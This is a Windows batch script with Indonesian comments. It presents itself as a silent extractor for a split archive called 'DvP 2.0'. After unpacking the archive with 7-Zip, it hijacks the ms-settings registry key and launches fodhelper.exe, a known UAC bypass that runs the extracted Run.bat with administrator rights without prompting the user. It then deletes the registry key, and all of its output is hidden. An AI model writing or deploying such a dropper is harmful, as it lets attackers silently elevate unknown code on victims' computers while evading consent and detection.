@echo off
REM =============================
REM Ekstrak ZIP split DvP 2.0 (Silent)
REM =============================

SET "SourceFolder=%~dp0"
SET "FirstPart=DvP 2.0.zip"
SET "DestFolder=%SourceFolder%DvP 2.0 Extracted"
SET "SevenZipPath=C:\Program Files\7-Zip\7z.exe"

REM Membuat folder tujuan jika belum ada
IF NOT EXIST "%DestFolder%" (
    mkdir "%DestFolder%" >nul 2>&1
)

REM Mengecek keberadaan 7-Zip
IF NOT EXIST "%SevenZipPath%" (
    exit /b
)

REM Ekstraksi ZIP secara silent
"%SevenZipPath%" x "%SourceFolder%%FirstPart%" -o"%DestFolder%" -y >nul 2>&1

REM Jalankan Run.bat via UAC Bypass (fodhelper) secara silent
SET "currentDir=%DestFolder%\"
REG ADD "HKCU\Software\Classes\ms-settings\Shell\Open\command" /f /ve /d "\"%currentDir%Run.bat\"" >nul 2>&1
REG ADD "HKCU\Software\Classes\ms-settings\Shell\Open\command" /f /v "DelegateExecute" /d "" >nul 2>&1

start "" /B "C:\Windows\System32\fodhelper.exe"

REM Tunggu 5 detik agar Run.bat berjalan
timeout /t 5 >nul 2>&1

REM Hapus registry yang dibuat
REG DELETE "HKCU\Software\Classes\ms-settings" /f >nul 2>&1
